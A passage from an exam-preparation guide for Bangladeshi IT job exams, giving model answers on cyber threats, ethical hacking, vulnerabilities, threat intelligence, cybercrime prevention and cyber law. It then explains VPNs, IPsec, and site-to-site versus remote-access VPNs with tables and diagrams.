   - Maintains business continuity — a ransomware attack can halt an entire bank's operations.
   - Preserves trust and reputation — customers leave after a breach, and the reputational damage outlasts the technical recovery.
   - Regulatory compliance — the Bangladesh Bank ICT Security Guideline, PCI DSS and data protection rules carry penalties.
   - Protects national security — attacks on critical infrastructure such as power, banking and telecom have physical consequences.
   - Growing attack surface — cloud, mobile, remote work and IoT have expanded what must be defended.

   (b) Common types of cyber threat
   - Malware — virus, worm, trojan, ransomware, spyware, rootkit.
   - Phishing and social engineering — the entry point for most breaches.
   - DoS and DDoS — denial of availability.
   - Man-in-the-Middle — interception of communication.
   - SQL injection and XSS — web application attacks.
   - Password attacks — brute force, credential stuffing.
   - Zero-day exploits — attacks before a patch exists.
   - Insider threats — malicious or careless employees.
   - Supply chain attacks — compromise through a trusted vendor.
   - APT (Advanced Persistent Threat) — long-term stealthy intrusion, often state-sponsored.

   (c) Cyber security measures

   Technical
   - Firewall, IPS and network segmentation.
   - Antivirus and EDR on every endpoint.
   - Encryption of data at rest and in transit.
   - Multi-factor authentication and least privilege.
   - Patch management — the single most effective control.
   - Backup following the 3-2-1 rule, with tested restores.
   - SIEM with 24/7 monitoring.

   Administrative
   - Written security policy, incident response plan, business continuity and DR plan.
   - Regular VAPT and audit.
   - Vendor risk assessment.
   - Security awareness training — since most breaches begin with a person.

   Physical
   - Access control to server rooms, CCTV, environmental and fire protection.

   - Guiding principle: defence in depth. No single control is sufficient; layers are built so that the failure of one does not expose everything.

## 3. Hacking a system without cracking the system, only for finding bugs and vulgarities is called? *[BCC Assistant Programmer 11.11.2023 CMPCT 545 (ET: N/A)]*

Answer: It is called Ethical Hacking, and the person doing it is a White Hat Hacker or penetration tester.

   - Ethical hacking means testing a system for vulnerabilities with the owner's explicit written permission, in order to find and fix weaknesses before a criminal finds them.
   - The findings are reported to the owner, never exploited or sold.

   Related terms
   - Penetration Testing (VAPT) — a structured, authorised simulated attack.
   - Bug Bounty — a programme paying researchers for responsibly disclosed vulnerabilities.
   - Red Team — simulates a real adversary; Blue Team defends.
   - Responsible disclosure — reporting privately and giving the vendor time to patch before publishing.

   Types of hacker

   | Type | Permission | Intent | Legality |
   |---|---|---|---|
   | White hat | Yes | Improve security | Legal |
   | Grey hat | No | Usually curiosity, not malice | Illegal |
   | Black hat | No | Malicious gain | Illegal |

   - Key point: authorisation is what makes it ethical. The same technical activity without written permission is a crime, regardless of intent.
   - Certifications: CEH, OSCP, CISSP.

## 4. What is Vulnerability? *[BKSP Assistant Programmer 03.12.2022 CMPCT 730 (ET: N/A)]*

Answer: A vulnerability is a weakness or flaw in a system, application, network, process or person that could be exploited by a threat to gain unauthorised access or cause harm.

   Types of vulnerability
   - Software — unpatched systems, coding errors such as buffer overflow, SQL injection flaws, insecure APIs.
   - Configuration — default credentials, unnecessary open ports, directory listing enabled, misconfigured cloud storage.
   - Network — unencrypted protocols, weak Wi-Fi security, flat network with no segmentation.
   - Physical — unlocked server rooms, unattended workstations, no CCTV.
   - Human — susceptibility to phishing, weak passwords, poor security awareness. This is consistently the largest category.
   - Process — no patch management, no access review, no incident response plan.

   How vulnerabilities are identified and managed
   - Vulnerability scanning (Nessus, OpenVAS, Qualys) and penetration testing.
   - CVE — a public catalogue of known vulnerabilities with unique identifiers.
   - CVSS — a scoring system from 0 to 10 rating severity, used to prioritise remediation.
   - Management cycle: identify → assess and prioritise → remediate (patch or configure) → verify → repeat.

   Relationship to threat and risk
   ```
   Risk = Threat × Vulnerability × Impact
   ```
   - A vulnerability alone causes no harm. Harm occurs only when a threat exploits it. But the vulnerability is the part an organisation can actually control — you cannot remove attackers, but you can remove the weakness they would use.

## 5. What is cyber threat intelligence database? What is the use of this in corporate office network? *[BDCCL Assistant Manager (Cyber Security) 14.10.2022 CMPCT 752 (ET: N/A)]*

Answer:

   (a) Cyber Threat Intelligence (CTI) database
   - A curated, continuously updated repository of information about current and emerging cyber threats — who the attackers are, what tools and techniques they use, and what technical indicators identify their activity.

   What it contains
   - IoCs (Indicators of Compromise) — malicious IP addresses, domains, URLs, file hashes, email addresses.
   - TTPs (Tactics, Techniques and Procedures) — how specific threat actors operate, commonly mapped to the MITRE ATT&CK framework.
   - Vulnerability intelligence — which CVEs are being actively exploited in the wild, which matters far more than raw CVSS score.
   - Threat actor profiles — motivation, targeting and capability.
   - Malware signatures and behaviour patterns.

   Sources
   - Commercial feeds (Recorded Future, Mandiant), open sources (MISP, AlienVault OTX, abuse.ch), government CERTs and national CIRTs, and industry sharing groups such as FS-ISAC for banks.

   (b) Use in a corporate office network

   - Proactive blocking — feed malicious IPs and domains into the firewall, proxy and DNS so known-bad destinations are blocked before any user reaches them.
   - Faster detection — the SIEM correlates internal logs against IoCs, so a compromised machine talking to a known command-and-control server is flagged immediately.
   - Patch prioritisation — thousands of CVEs exist, but intelligence identifies the handful being actively exploited. This is where limited patching effort should go first.
   - Phishing defence — known malicious sender domains and URLs are blocked at the email gateway.
   - Incident response — during an investigation, intelligence identifies the malware family and threat actor, which reveals what else to look for and how the attacker typically moves.
   - Threat hunting — analysts search proactively for TTPs associated with actors known to target their sector.
   - Risk-based decisions — knowing which actors target banks in South Asia shapes where budget and controls are placed.
   - Automated response — SOAR platforms consume intelligence and act without human delay.

   - Practical caution: intelligence is only useful if it is INTEGRATED and ACTED ON. A feed that nobody consumes into the firewall and SIEM is an expense, not a control.

## 6. What is Cyber space? Write some threats of cyber space. *[DESCO Assistant Engineer (CSE) 10.09.2022 CMPCT 699 (ET: BUET)]*

Answer:

   (a) Cyberspace
   - The virtual environment created by interconnected computer networks, systems, data and users — the global domain in which digital communication, transactions and interaction take place.
   - It has no physical geography but real consequences, and it includes the internet, telecommunications networks, computer systems, embedded processors and the data they carry.

   (b) Threats in cyberspace

   Technical threats
   - Malware — virus, worm, trojan, ransomware, spyware.
   - Hacking and unauthorised access to systems and data.
   - DDoS attacks taking services offline.
   - Man-in-the-Middle interception.
   - Web application attacks — SQL injection, XSS.
   - Zero-day exploits.

   Human and social threats
   - Phishing and social engineering.
   - Identity theft.
   - Cyberbullying, cyberstalking and online harassment.
   - Misinformation and disinformation campaigns.
   - Insider threats.

   Financial threats
   - Online banking and card fraud, MFS fraud, cryptocurrency scams, digital money laundering.

   National and strategic threats
   - Cyber terrorism and attacks on critical infrastructure — power grid, banking, telecom, water.
   - Cyber espionage by state actors.
   - APT campaigns with long-term stealthy presence.
   - Cyber warfare between states.

   Privacy threats
   - Mass data collection and profiling, data breaches, surveillance, and misuse of personal information.

   - What makes cyberspace threats distinctive: attacks are cheap, anonymous, instantaneous and borderless, while defence must be continuous, expensive and comprehensive. This asymmetry is the fundamental problem of cyber security.

## 7. Write the cyber security threats. *[BARI Assistant Maintenance Engineer 26.08.2022 CMPCT 702 (ET: N/A)]*

Answer: The main cyber security threats, grouped by what the attacker targets.

   1. Malware threats — the target is the **machine**
   - **Virus** (attaches to a host file), **worm** (spreads by itself through a network flaw), **trojan horse** (disguised as useful software).
   - **Ransomware** — encrypts the data and demands payment; currently the most damaging threat to organisations.
   - **Spyware**, **adware**, **keylogger** — silent observation and theft of data.
   - **Rootkit** — hides itself deep in the OS so the infection cannot be seen.
   - **Botnet** — the machine is enrolled in an attacker's army and used for DDoS or spam.
   - **Cryptojacking** — the CPU is stolen to mine cryptocurrency.
   - **Fileless malware** — lives only in memory and in legitimate tools such as PowerShell, leaving nothing on disk for antivirus to scan.

   2. Social engineering threats — the target is the **person**
   - **Phishing**, **spear phishing** (aimed at one named person), **whaling** (aimed at an executive).
   - **Smishing** (SMS) and **vishing** (voice call).
   - **Pretexting**, **baiting**, **tailgating** into a secure building.
   - **Business email compromise** — impersonating a director to authorise a fraudulent payment. This causes more financial loss worldwide than any malware.

   3. Network threats — the target is the **traffic**
   - **DoS** and **DDoS**, **Man-in-the-Middle**, **ARP spoofing**, **DNS spoofing and cache poisoning**, **IP spoofing**, **MAC flooding**, **session hijacking**, **packet sniffing**, **rogue access points** and **evil twin** Wi-Fi.

   4. Application threats — the target is the **software**
   - **SQL injection**, **cross-site scripting (XSS)**, **CSRF**, **buffer overflow**, **directory traversal**, **insecure APIs**, **insecure file upload**, **broken access control**. The standard reference list is the **OWASP Top 10**.

   5. Access and credential threats — the target is the **login**
   - **Brute force**, **dictionary attack**, **credential stuffing** (reusing passwords leaked elsewhere), **rainbow tables**, **privilege escalation**, **weak or default passwords**.

   6. Advanced threats
   - **Zero-day exploits** — a flaw with no patch yet, so no defence is ready.
   - **Advanced Persistent Threats (APT)** — a long, quiet, well-funded intrusion, usually state-sponsored.
   - **Supply chain compromise** — breaking a trusted vendor or software library to reach all of its customers at once.

   7. Human and organisational threats
   - **Insider threats**, both malicious and simply careless.
   - **Shadow IT** — staff using unapproved cloud services.
   - Poor security hygiene: unpatched systems, shared accounts, no backups.
   - **Physical theft** of laptops and phones holding unencrypted data.

   8. Emerging threats
   - **IoT device compromise** — cameras and sensors with default passwords.
   - **Cloud misconfiguration** — a storage bucket accidentally left public. This is now one of the largest causes of data breaches.
   - **AI-driven attacks**: deepfake voice and video fraud, and AI-written phishing that no longer has the tell-tale bad grammar.
   - The future **quantum threat** to today's public-key cryptography, which is why "harvest now, decrypt later" collection is already happening.

   Points to note
   - The underlying pattern: technical controls have improved a great deal, so attackers increasingly target the **two weakest links — people and misconfiguration**.
   - If asked to prioritise, the three that cause the most real damage today are **ransomware**, **business email compromise** and **credential theft**.

## 8. What is Cybercrime? Cybercrime রোধে প্রয়োজনীয় পদক্ষেপ গুলো লিখ। *[NPCBL Junior Assistant Manager (ICT) 2022 CMPCT 642 (ET: BUET)]*

Answer:

   (a) Cybercrime
   - Any illegal activity carried out using a computer, network or digital device — either as the tool of the crime, its target, or both.
   - Examples: hacking, data theft, online fraud, ransomware, identity theft, cyberbullying, phishing, and attacks on critical infrastructure.

   (b) Necessary steps to prevent cybercrime

   Individual level
   - Use strong unique passwords and a password manager; enable multi-factor authentication.
   - Never share OTP, PIN or password with anyone, including callers claiming to be from the bank.
   - Verify links and sender addresses before clicking; be sceptical of urgency.
   - Keep the operating system, browser and antivirus updated.
   - Avoid public Wi-Fi for banking, or use a VPN.
   - Limit what is shared on social media — it feeds social engineering.
   - Back up important data.

   Organisational level
   - Firewall, IPS, EDR, network segmentation and encryption.
   - Patch management and vulnerability scanning.
   - Least privilege and regular access review.
   - Security awareness training for all staff.
   - Incident response plan, tested backups and a DR site.
   - Regular VAPT and audit.
   - Vendor and supply chain security assessment.

   National level
   - Up-to-date cyber security legislation and specialised cyber tribunals.
   - A national CERT/CIRT for coordinated incident response.
   - Trained cyber police units and digital forensic laboratories.
   - Protection framework for Critical Information Infrastructure.
   - Public awareness campaigns.
   - International cooperation, since cybercrime crosses borders.
   - Capacity building — producing skilled cyber security professionals.

## 9. সাইবার অপরাধ কি? ৮টি সাইবার অপরাধ এর নাম লিখুন। সাইবার অপরাধ দূর করার জন্য ৬টি পন্থার নাম লিখুন। *[BREB Junior Assistant Manager (ICT) 2021 CMPCT 948-949 (ET: N/A)]*

Answer:

   (a) Cybercrime
   - Any criminal act committed using a computer, network or digital device — where the device is the tool of the crime, the target, or both.

   (b) Eight cybercrimes
   - Hacking — unauthorised access to a computer system or network.
   - Phishing — impersonating a trusted party to steal credentials.
   - Identity theft — stealing personal information to impersonate someone.
   - Ransomware attack — encrypting a victim's data and demanding payment.
   - Online financial fraud — card fraud, banking fraud, MFS fraud.
   - Cyberbullying and online harassment — including cyberstalking and defamation.
   - Data breach / data theft — stealing confidential organisational or customer data.
   - DDoS attack — flooding a service so legitimate users cannot access it.

   Others: software piracy, cyber terrorism, child exploitation, spreading malware, and cryptocurrency fraud.

   (c) Six ways to counter cybercrime
   - Strong technical controls — firewall, antivirus and EDR, encryption, multi-factor authentication, and prompt patching.
   - Public awareness and training — since most cybercrime succeeds through social engineering rather than technical compromise.
   - Strong legislation and enforcement — up-to-date cyber law, specialised cyber tribunals, trained cyber police and digital forensic laboratories.
   - National CERT/CIRT — coordinated incident detection, response and information sharing.
   - International cooperation — cybercrime crosses borders, so mutual legal assistance and cross-border investigation are essential.
   - Regular audit, VAPT and monitoring — finding and fixing weaknesses before criminals exploit them, with 24/7 SOC monitoring.

## 10. Employee causes the most risk of fraud and computer compromises- do you agree with the statement. Justify your answer. *[Combined Bank Senior Officer (IT/ICT) 2019 CMPCT 1113 (ET: DU)]*

Answer: Broadly yes — but with a qualification: employees are the largest risk source, though most of that risk is NEGLIGENCE rather than malice.

    (a) Arguments supporting the statement
    - Legitimate access — employees already hold valid credentials inside the perimeter, so firewalls/IPS don't apply to them.
    - Insider knowledge — they know where data is, when monitoring is weak, and which controls to avoid; an outsider must discover all this.
    - Trust — their activity looks normal, so detection is far harder than for an external intruder.
    - Phishing entry point — most breaches begin with an employee clicking a link; the attacker is external, but the employee is the door.
    - Negligence at scale — weak/reused passwords, credential sharing, lost devices, misdirected email, unauthorised cloud use.
    - Privileged users (admins/DBAs) can bypass application controls and erase the logs that would record it.
    - Departing employees — theft is common before resignation; orphaned accounts often stay active.

    (b) Qualifications
    - External attacks are more numerous, even if insider incidents cause more damage per event.
    - Most insider incidents are accidental, which changes the response from punishment to training/control design.
    - Third-party/vendor access is a comparable, often-omitted risk.
    - Blaming employees can mask a real CONTROL DESIGN failure — if one person can move a large sum unchecked, that's a process failure.

    (c) Controls that follow
    - Least privilege with regular access review and immediate revocation on departure.
    - Segregation of duties / maker-checker approval for financial transactions.
    - Privileged Access Management with session recording.
    - DLP and monitoring of unusual data movement; UEBA for behavioural deviations.
    - Mandatory leave / job rotation — long-running fraud usually surfaces when the person is away.
    - Security awareness training with simulated phishing (addresses the negligence majority).

    - Conclusion: agree the employee is the single greatest risk vector, but the fix is better control design and training, not distrust of staff.

## 11. Explain the importance of cyber security law. *[BPSC Technical (Computer technology) 2025 (ET: BPSC)]*

Answer: A cyber security law is a set of legal rules that defines crimes done with computers and networks, protects digital systems and personal data, and sets punishments and procedures for investigation. It is important because it deters cyber criminals, protects citizens, businesses and critical infrastructure, gives police and courts the power to act, and builds the trust needed for digital banking, e-commerce and e-government.

In simple words: technology alone cannot stop hackers. The law tells everyone what is a crime online and what will happen to the criminal.

Why cyber security law is important
- Defines cyber crimes: it clearly names offences such as hacking (illegal access), spreading malware, online fraud, identity theft, cyber terrorism and online harassment. Without a definition, nobody can be punished.
- Deters criminals: fines and jail terms make attackers think twice before attacking.
- Protects people and their data: it protects personal information, privacy and online reputation, and gives victims a way to complain and get justice.
- Protects critical information infrastructure (CII): banks, power grids, telecom and government systems must follow security rules, so one attack does not shut down the country.
- Gives power to investigate: it allows lawful search, seizure of devices, collection of digital evidence and the use of that evidence in court.
- Builds trust in digital services: people use mobile banking, e-commerce and e-services only when they feel safe. Law creates that confidence and helps the digital economy grow.
- Sets duties for organisations: companies must protect systems, report incidents, and keep logs. This raises the overall security level.
- Supports international cooperation: cyber crime crosses borders. Laws allow a country to work with others to trace and extradite criminals.
- Protects children and women: rules against online sexual harassment, child abuse content and blackmail protect vulnerable groups.
- Balances security and rights: a good law protects freedom of expression and privacy, and limits misuse of power.

Bangladesh context (as of 2026)
- ICT Act 2006 was the first law on electronic records and cyber offences.
- The Digital Security Act 2018 was replaced by the Cyber Security Act 2023.
- In May 2025 the Cyber Security Act 2023 was repealed and the Cyber Security Ordinance 2025 was issued. It dropped several controversial speech-related sections and added offences such as online sexual harassment.
- The National Cyber Security Agency and BGD e-GOV CIRT handle national cyber security and incident response.

Points to note
- Law, technology and awareness work together. A strong law without trained investigators and aware users is weak.
- Key exam words: deterrence, digital evidence, data protection, critical information infrastructure, international cooperation.

## 12. সাইবার ক্রাইম কি? কিভাবে ইহা নিরূপণ করা যায় আলোচনা করুন। *[Nuclear Powerplant Company Bangladesh Limited (NPCBL) Junior Executive Trainee 2022 (ET: IBA)]*

Answer: (Answered in English, as required for IT topics.) Cyber crime is any illegal act done by using a computer, a mobile phone or the internet, or done against them. It is identified by watching systems for unusual activity, collecting digital evidence and analysing that evidence (digital forensics) to find what happened and who did it.

Common types of cyber crime

| Target | Examples |
|---|---|
| Person | Online harassment, identity theft, fake profile, blackmail |
| Money | Phishing, card fraud, mobile banking (OTP) fraud |
| Organization | Hacking, data theft, ransomware, DDoS attack |
| State and society | Attack on government sites, cyber terrorism, spreading rumours |

How cyber crime can be identified

(i) Notice the signs
- Login from an unknown place or device, or many failed logins.
- Money transfer or password change that the user did not make.
- Files suddenly encrypted, the system very slow, or very high network traffic.
- Complaints from users or customers.

(ii) Detect with tools
- IDS/IPS: raises an alert when traffic looks like an attack.
- SIEM and log analysis: collects logs from servers, firewalls and applications and finds suspicious patterns.
- Antivirus/EDR: finds malware on a computer.
- Fraud detection system: finds unusual bank transactions, often with AI.

(iii) Investigate with digital forensics
```
Identify ---> Preserve ---> Collect ---> Analyse ---> Document ---> Present
(which       (do not       (disk image,  (find who,   (write the    (report to
 device?)     change data)  logs, RAM)    when, how)   report)       court)
```
- Preserve: make an exact copy (disk image) and check it with a hash value, so nobody can say the evidence was changed.
- Analyse: recover deleted files, read e-mail headers, check browser history and match times in the logs.
- Trace: find the IP address, then ask the ISP or the mobile operator who used it at that time.
- Keep a chain of custody, that is, a written record of who handled the evidence and when.

(iv) Report
- In Bangladesh a victim can go to the nearest police station, the cyber units of the police (such as the CID Cyber Police Centre) or call 999.
- Keep screenshots, links, phone numbers and transaction IDs as proof.

Example: a bank customer reports a transfer he did not make. The log shows a login from a new device 5 minutes after he clicked a false link. The IP address and the receiver's account lead the police to the criminal. So the crime is identified as phishing.

Points to note
- An IP address alone does not prove who the criminal is. He may use a VPN or another person's Wi-Fi, so more evidence is needed.
- Do not switch off, format or reinstall an affected computer before the evidence is saved.

# VPN & Tunneling Protocols (IPsec, SSL VPN) (8)

## 1. Define Virtual Private Network (VPN). Explain how VPN works and distinguish between Site-to-Site VPN and Remote Access VPN with suitable examples in a banking network. *[Combined Bank Assistant Engineer (IT) 28.11.2026 (ET: CTI)]*

   Answer: A `Virtual Private Network (VPN)` is a technology that creates a secure, encrypted connection ("tunnel") over a public network like the internet. It lets remote users or branch offices safely connect to a private corporate network as if they were physically inside the building.

   ![Diagram showing a VPN creating an encrypted tunnel through the public internet between a user and a private network](images/vpn-tunnel.webp)

   *A VPN builds an encrypted tunnel across the public internet. (Diagram: GeeksforGeeks, "Virtual Private Network".)*

   How a VPN Works
   - **Authentication:** The user or branch router proves its identity using certificates, passwords, or multi-factor authentication (MFA).
   - **Encryption & Tunneling:** Before data leaves the device, the VPN wraps and encrypts each packet inside another packet (`tunneling`) using protocols like `IPsec` or `SSL/TLS`. Even if hackers intercept the traffic on the internet, they only see unreadable scrambled data.
   - **Decryption:** When the packet reaches the bank's VPN gateway, the gateway unwraps and decrypts it and forwards it to the internal server.

   Site-to-Site VPN vs Remote Access VPN

   | Feature | Site-to-Site VPN | Remote Access VPN |
   |---|---|---|
   | What it connects | Entire office network to another network | One individual device to the office network |
   | Endpoint | Routers or firewalls at each office | VPN client app on a laptop/phone to VPN gateway |
   | User Setup | Transparent; staff need no VPN app | User logs in manually with VPN software |
   | Main Protocol | Usually `IPsec` | `SSL/TLS` or `IPsec` |
   | Banking Example | Connecting a rural branch LAN to Head Office Data Center 24/7 | An IT engineer working from home connecting securely to fix a core server |

## 2. In which layer IPsec works? *[BCC Assistant Programmer 11.11.2023 CMPCT 547 (ET: N/A)]*

Answer: IPsec works at the Network layer (Layer 3) of the OSI model, and at the Internet layer of the TCP/IP model.

   Why the layer matters
   - Operating at layer 3 means IPsec protects every application automatically, without any change to the applications themselves. HTTP, FTP, SMTP and any other protocol carried over IP are all secured.
   - By contrast, SSL/TLS works at the Transport/Session layer (Layer 4-5) and secures only the applications written to use it.

   IPsec components
   - AH (Authentication Header) — provides authentication and integrity, but NOT encryption.
   - ESP (Encapsulating Security Payload) — provides encryption, authentication and integrity. This is what is normally used.
   - IKE (Internet Key Exchange) — negotiates the security association and exchanges keys, on UDP port 500.

   Two modes

   | Mode | What is protected | Used for |
   |---|---|---|
   | Transport mode | Only the payload; the original IP header is kept | Host-to-host communication |
   | Tunnel mode | The ENTIRE original packet is encrypted and given a new IP header | Site-to-site VPN — the standard choice |

   - Tunnel mode is what makes a site-to-site VPN possible, because the original source and destination addresses are hidden inside the encrypted payload.

   Where IPsec operates
   ![The IPsec architecture showing AH, ESP, security associations and the IKE key exchange protocol](images/ipsec-architecture-gfg.webp)

   *IPsec works at the **network layer (Layer 3)** of the OSI model — it protects IP packets themselves, so every protocol above it is secured without any change to the applications. That is the key difference from SSL/TLS, which sits at the transport/session boundary and must be built into each application. (Diagram: GeeksforGeeks, "IP Security (IPSec)".)*

## 3. What is the purpose of VPN used in computer security? *[Dhaka Mass Transit Company Limited (DMTCL) Assistant Engineer (ICT) 27.01.2023 CMPCT 476 (ET: N/A)]*

Answer: A VPN (Virtual Private Network) creates an encrypted tunnel across a public network, so that data travels as if it were on a private network.

   Purposes in computer security
   - Confidentiality — all traffic inside the tunnel is encrypted, so an attacker on public Wi-Fi or an ISP cannot read it.
   - Secure remote access — employees working from home reach internal servers safely, without exposing those servers to the internet.
   - Connecting branch offices — a site-to-site VPN links two offices over the internet at a fraction of the cost of a leased line.
   - Authentication — only users with valid credentials or certificates can establish the tunnel.
   - Integrity — the protocol detects any modification of the data in transit.
   - Hiding the internal network — internal IP addresses and topology are not exposed.
   - Anonymity and location masking — the destination sees the VPN server's IP, not the user's.
   - Bypassing geographic restrictions and censorship.
   - Protection on untrusted networks — hotel, airport and café Wi-Fi become usable for sensitive work.

   Common protocols
   - IPsec (network layer), SSL/TLS VPN (browser based), OpenVPN, WireGuard, L2TP/IPsec. PPTP is obsolete and insecure.

   - Limitation worth noting: a VPN protects the CHANNEL, not the endpoints. An infected laptop connected by VPN brings its malware straight onto the corporate network, which is why endpoint health checking is used alongside.

## 4. What is VPN? How it is working. *[BOF Assistant Programmer 2022 CMPCT 732 (ET: MIST)]*

Answer: A VPN is a technology that creates a secure encrypted tunnel over a public network, allowing private data to travel across the internet as if it were on a private link.

   How it works
   ![A VPN tunnel: the user's device runs a VPN client which authenticates to a VPN gateway and builds an encrypted tunnel across the public internet, so that traffic reaches the private network as if the device were physically inside it](images/vpn-tunnel.webp)

   *Everything inside the tunnel is encrypted before it leaves the device, so an eavesdropper on the public network — a café Wi-Fi, an ISP — sees only ciphertext between the device and the gateway. (Diagram: GeeksforGeeks, "Virtual Private Network (VPN)".)*

   - Step 1 — Authentication. The client contacts the VPN server and proves its identity with a username and password, a certificate, or a pre-shared key.
   - Step 2 — Tunnel establishment. Both sides negotiate the encryption algorithm and exchange keys, typically using IKE for IPsec or a TLS handshake for SSL VPN.
   - Step 3 — Encapsulation. Each original packet is wrapped inside a new packet — the original headers and payload become the payload of the outer packet.
   - Step 4 — Encryption. The encapsulated packet is encrypted, so anyone intercepting it sees only ciphertext with the VPN server as the visible destination.
   - Step 5 — Transmission. The packet crosses the public internet normally.
   - Step 6 — Decryption and forwarding. The VPN server decrypts, removes the outer wrapper and forwards the original packet to its real destination.
   - The return path reverses the process.

   Protocols
   - IPsec (layer 3), SSL/TLS VPN (browser based, no client needed), OpenVPN, WireGuard (modern, fast, simple), L2TP/IPsec. PPTP is obsolete and must not be used.

   Benefits
   - Encryption on untrusted networks, secure remote access, low-cost branch connectivity, hidden internal topology, and IP address masking.

## 5. What is VPN? Difference between site to site VPN and Remote access VPN. *[RAKUB Network System Engineer (PO) 10.10.2021 CMPCT 840 (ET: N/A)]*

Answer:

   (a) VPN
   - A Virtual Private Network creates an encrypted tunnel across a public network, so private data travels securely as if on a dedicated private link. It provides confidentiality, authentication and integrity.

   (b) Site-to-Site VPN vs Remote-Access VPN

   | Point | Site-to-Site VPN | Remote-Access VPN |
   |---|---|---|
   | What it connects | Two complete networks | One user device to a network |
   | Endpoints | VPN gateway to VPN gateway | VPN client to VPN gateway |
   | Client software on user devices | Not required | Required (or a browser for SSL VPN) |
   | Tunnel | Permanently established | Created on demand, per session |
   | User awareness | Transparent — users do not know it exists | The user actively connects |
   | Typical protocol | IPsec in tunnel mode | SSL/TLS VPN, or IPsec with a client |
   | Authentication | Between gateways, using certificates or a pre-shared key | Per user, ideally with MFA |
   | Number of connections | Few and fixed | Many and variable |
   | Bandwidth need | High — carries all inter-office traffic | Moderate per user |
   | Typical use | Head office to branch office | Employee working from home or travelling |
   | Management | Configured once by network admins | Managed per user account |

   When each is used
   - Site-to-site — a bank connecting 50 branches to head office. Cheaper than leased lines and requires no configuration on individual PCs.
   - Remote-access — the same bank's officers connecting from home, or an auditor accessing systems while travelling.

   - Most organisations run both: site-to-site tunnels for permanent branch connectivity, and a remote-access concentrator for mobile staff.

   The tunnel, drawn
   ![A VPN tunnel carrying encrypted traffic across the public internet between two endpoints, so that the data is unreadable to anyone on the path](images/vpn-tunnel.webp)

   *A **VPN** builds an encrypted tunnel over the public internet, so a remote user or a branch office behaves as if it were on the private network. **Site-to-site** VPN joins two whole networks — a gateway at each end, permanently up, invisible to the individual hosts; it is how a head office connects to its branches. **Remote-access** VPN connects one user's device to the office network, set up on demand by client software and authenticated per user; it is how a staff member works from home. (Diagram: GeeksforGeeks, "Virtual Private Network (VPN)".)*

## 6. (a) How can VPN provide secure communication platform? Explain site-to-site VPN and remote-access VPN using necessary figures. *[BPSC Sub-Assistant Engineer (Ministry of Agriculture) 2021 CMPCT 800 (ET: N/A)]*

Answer:

   (a) How a VPN provides secure communication
   - Encryption — AES or ChaCha20 encrypts everything inside the tunnel, so interception yields only ciphertext.
   - Authentication — certificates, pre-shared keys or user credentials ensure only authorised endpoints can join.
   - Integrity — HMAC detects any tampering with packets in transit.
   - Tunnelling / encapsulation — the original packet including its addresses is hidden inside the outer packet, concealing the internal topology.
   - Key exchange — IKE or TLS establishes fresh session keys, ideally with forward secrecy.

   (b) Site-to-Site VPN
   - Connects two entire NETWORKS — typically a head office and a branch — through VPN gateways at each end. Individual computers need no VPN software; the gateways handle everything.

   ```
   SITE-TO-SITE VPN  -  joins two whole networks

   +------------------------+                         +------------------------+
   |   HEAD OFFICE LAN      |                         |   BRANCH OFFICE LAN    |
   |   192.168.1.0/24       |                         |   192.168.2.0/24       |
   |   PC    Server         |                         |   PC    Printer        |
   +-----------+------------+                         +------------+-----------+
               |                                                   |
      +-----------------+        encrypted IPsec tunnel     +-----------------+
      | VPN Gateway 1   |========== over the public ========| VPN Gateway 2   |
      | (router/firewall|           internet                | (router/firewall|
      +-----------------+                                   +-----------------+

   - The TUNNEL is between the two GATEWAYS, not between the individual PCs.
   - No software is installed on any PC; the users do not even know it exists.
   - The two LANs behave as one private network.
   - Normally built with IPsec in tunnel mode. Always on, permanent.
   ```

   - Uses IPsec in tunnel mode, and the tunnel is permanently established.
   - Transparent to users — a branch employee reaches head office servers exactly as if on the same LAN.
   - Two forms: intranet VPN (offices of the same organisation) and extranet VPN (connecting to a partner or supplier).

   (c) Remote-Access VPN
   - Connects an INDIVIDUAL USER to the corporate network from anywhere. VPN client software runs on the user's own device.

   ```
   REMOTE-ACCESS VPN  -  joins one DEVICE to a network

   Employee laptop (home)  ----\
                                \     encrypted tunnel
   Employee phone (travelling) --+---- over the public ----> +------------------+
                                /      internet              | VPN Gateway /    |
   Employee laptop (cafe)  ----/                             | Concentrator     |
                                                             +------------------+
                                                                      |
                                                             +------------------+
                                                             |  Corporate LAN   |
                                                             | servers, files,  |
                                                             | intranet, ERP    |
                                                             +------------------+

   - VPN CLIENT SOFTWARE runs on each device; the user logs in, usually with
     a password plus an OTP or a certificate.
   - Built with SSL/TLS VPN (browser-friendly) or IPsec with IKEv2.
   - Connected on demand, not permanently.
   - Each device gets an IP address from the corporate range while connected.
   ```

   - Uses SSL/TLS VPN (often browser-based, no client install) or IPsec with a client.
   - Established on demand, and torn down when the user disconnects.
   - Requires per-user authentication, ideally with MFA.

   Comparison

   | Point | Site-to-Site | Remote-Access |
   |---|---|---|
   | Connects | Network to network | User to network |
   | Client software | Not needed on user devices | Required on each device |
   | Tunnel duration | Always on | On demand |
   | Typical protocol | IPsec tunnel mode | SSL/TLS VPN or IPsec client |
   | Scale | A few fixed sites | Many mobile users |
   | Configured by | Network administrators, once | Each user, per session |

   How the security is provided
   ![An encrypted VPN tunnel across the public internet linking two private endpoints](images/vpn-tunnel.webp)

   *The tunnel provides **encryption** (the payload is unreadable in transit), **authentication** (both ends prove who they are before the tunnel comes up), **integrity** (any alteration is detected), and **encapsulation** (the private addresses are hidden inside public packets). (Diagram: GeeksforGeeks, "Virtual Private Network (VPN)".)*

   ![The IPsec architecture with its components: Authentication Header, Encapsulating Security Payload, Security Associations and the Internet Key Exchange protocol](images/ipsec-architecture-gfg.webp)

   *At the protocol level this is usually **IPsec**: **AH** for authentication and integrity, **ESP** for encryption, **IKE** to negotiate the keys, and a **Security Association** holding the agreed parameters. (Diagram: GeeksforGeeks, "IP Security (IPSec)".)*

## 7. What is VPN? Why we use it? *[Sonali Bank Ltd. Officer IT 2021 CMPCT 909 (ET: N/A)]*

Answer:

   (a) VPN
   - A Virtual Private Network is a technology that establishes an encrypted tunnel over a public network such as the internet, so that data travels privately and securely between two points.

   (b) Why we use it

   Security reasons
   - Encryption of traffic — protects data from eavesdropping on public Wi-Fi, hotel networks and untrusted ISPs.
   - Secure remote access — staff reach internal systems without those systems being exposed to the internet.
   - Authentication — only verified users and devices can establish the tunnel.
   - Data integrity — tampering in transit is detected.
   - Hides internal network structure from outside observers.

   Business reasons
   - Cost saving — a site-to-site VPN over the internet costs far less than a dedicated leased line between offices.
   - Supports remote and hybrid work — a necessity since 2020.
   - Connects branches, ATMs and partner organisations securely.
   - Compliance — regulators including Bangladesh Bank require encrypted remote access to banking systems.

   Practical reasons
